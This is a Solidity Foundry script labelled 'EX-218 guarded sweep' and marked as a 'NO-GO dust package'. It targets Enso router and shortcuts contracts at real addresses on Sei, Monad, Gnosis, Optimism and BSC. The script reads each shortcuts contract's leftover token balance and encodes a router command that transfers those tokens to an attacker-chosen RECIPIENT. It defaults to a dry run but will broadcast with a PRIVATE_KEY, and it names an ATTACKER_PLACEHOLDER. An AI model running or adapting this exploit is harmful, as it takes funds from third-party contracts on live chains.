// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;

interface Vm {
    function envOr(string calldata, bool) external view returns (bool);
    function envOr(string calldata, string calldata) external view returns (string memory);
    function envUint(string calldata) external view returns (uint256);
    function envAddress(string calldata) external view returns (address);
    function envString(string calldata) external view returns (string memory);
    function startBroadcast(uint256) external;
    function stopBroadcast() external;
    function createSelectFork(string calldata) external returns (uint256);
}
interface IERC20 { function balanceOf(address) external view returns (uint256); }
struct Token { uint8 tokenType; bytes data; }
interface IEnsoRouterV2 { function routeSingle(Token calldata tokenIn, bytes calldata data) external payable returns (bytes memory); }
interface IEnsoRouterV1 { function routeSingle(address tokenIn, uint256 amountIn, bytes32[] calldata commands, bytes[] calldata state) external payable returns (bytes[] memory); }

/// @title EX-218 guarded sweep script. NO-GO dust package (profit < $5).
/// Env: RPC_URL, PRIVATE_KEY (broadcast only), RECIPIENT, TARGET (default sei_wsei), DRY_RUN (default true).
contract EX218Sweep {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant ATTACKER_PLACEHOLDER = 0x000000000000000000000000000000000000bEEF;

    function _cfg(string memory target) internal pure returns (uint256 chainId, address router, address shortcuts, address token, bool v2) {
        bytes32 h = keccak256(bytes(target));
        if (h == keccak256("sei_wsei")) return (1329, 0x300b3D30aaBf46b05983284f0297D966E92bbeB2, 0xE532C864B7eD73B5188B8410AD2Acd4a7ed7BA26, 0xE30feDd158A2e3b13e9badaeABaFc5516e95e8C7, true);
        if (h == keccak256("monad_wmon")) return (143, 0xCfBAa9Cfce952Ca4F4069874fF1Df8c05e37a3c7, 0x0d14f7c957bd15f5Bec423F9b1B51E122D90Fc76, 0x3bd359C1119dA7Da1D913D1C4D2B7c461115433A, true);
        if (h == keccak256("gnosis_weth")) return (100, 0xF75584eF6673aD213a685a1B58Cc0330B8eA22Cf, 0x4Fe93ebC4Ce6Ae4f81601cC7Ce7139023919E003, 0x6A023CCd1ff6F2045C3309768eAd9E68F978f6e1, true);
        if (h == keccak256("op_weeth")) return (10, 0xF75584eF6673aD213a685a1B58Cc0330B8eA22Cf, 0x4Fe93ebC4Ce6Ae4f81601cC7Ce7139023919E003, 0x5A7fACB970D094B6C7FF1df0eA68D99E6e73CBFF, true);
        if (h == keccak256("op_wsteth")) return (10, 0x80EbA3855878739F4710233A8a19d89Bdd2ffB8E, 0x7d585B0e27BBb3D981b7757115EC11F47c476994, 0x1F32b1c2345538c0c6f582fCB022739c4A194Ebb, false);
        if (h == keccak256("op_op")) return (10, 0x80EbA3855878739F4710233A8a19d89Bdd2ffB8E, 0x7d585B0e27BBb3D981b7757115EC11F47c476994, 0x4200000000000000000000000000000000000042, false);
        if (h == keccak256("bsc_btcb")) return (56, 0xF75584eF6673aD213a685a1B58Cc0330B8eA22Cf, 0x4Fe93ebC4Ce6Ae4f81601cC7Ce7139023919E003, 0x7130d2A12B9BCbFAe4f2634d864A1Ee1Ce3Ead9c, true);
        revert("unknown TARGET");
    }

    function _cmd(address token) internal pure returns (bytes32 c) {
        bytes memory b = abi.encodePacked(bytes4(0xa9059cbb), bytes1(0x01), bytes1(0x00), bytes1(0x01), bytes1(0xff), bytes1(0xff), bytes1(0xff), bytes1(0xff), bytes1(0x00), token);
        require(b.length == 32, "cmd len");
        assembly { c := mload(add(b, 32)) }
    }

    function run() external {
        bool dry = vm.envOr("DRY_RUN", true);
        string memory rpc = vm.envString("RPC_URL");
        require(bytes(rpc).length > 0, "RPC_URL empty");
        address recipient = vm.envAddress("RECIPIENT");
        string memory target = vm.envOr("TARGET", string("sei_wsei"));
        (uint256 chainId, address router, address shortcuts, address token, bool v2) = _cfg(target);
        require(block.chainid == chainId, "chainId mismatch");
        uint256 amount = IERC20(token).balanceOf(shortcuts);
        require(amount > 0, "no residual balance");
        bytes32[] memory commands = new bytes32[](1);
        commands[0] = _cmd(token);
        bytes[] memory state = new bytes[](2);
        state[0] = abi.encode(recipient);
        state[1] = abi.encode(amount);
        if (v2) {
            bytes memory inner = abi.encodeWithSelector(bytes4(0x95352c9f), bytes32(0), bytes32(0), commands, state);
            bytes memory callData = abi.encodeWithSelector(bytes4(0xb94c3609), Token({tokenType: 0, data: abi.encode(uint256(0))}), inner);
            if (dry) {
                (bool ok, bytes memory ret) = router.call(callData);
                require(ok, string(ret));
            } else {
                uint256 pk = vm.envUint("PRIVATE_KEY");
                vm.startBroadcast(pk);
                IEnsoRouterV2(router).routeSingle(Token({tokenType: 0, data: abi.encode(uint256(0))}), inner);
                vm.stopBroadcast();
            }
        } else {
            if (dry) {
                IEnsoRouterV1(router).routeSingle(0xEeeeeEeeeEeEeeEeEeEeeEEEeeeeEeeeeeeeEEeE, 0, commands, state);
            } else {
                uint256 pk = vm.envUint("PRIVATE_KEY");
                vm.startBroadcast(pk);
                IEnsoRouterV1(router).routeSingle(0xEeeeeEeeeEeEeeEeEeEeeEEEeeeeEeeeeeeeEEeE, 0, commands, state);
                vm.stopBroadcast();
            }
        }
    }
}
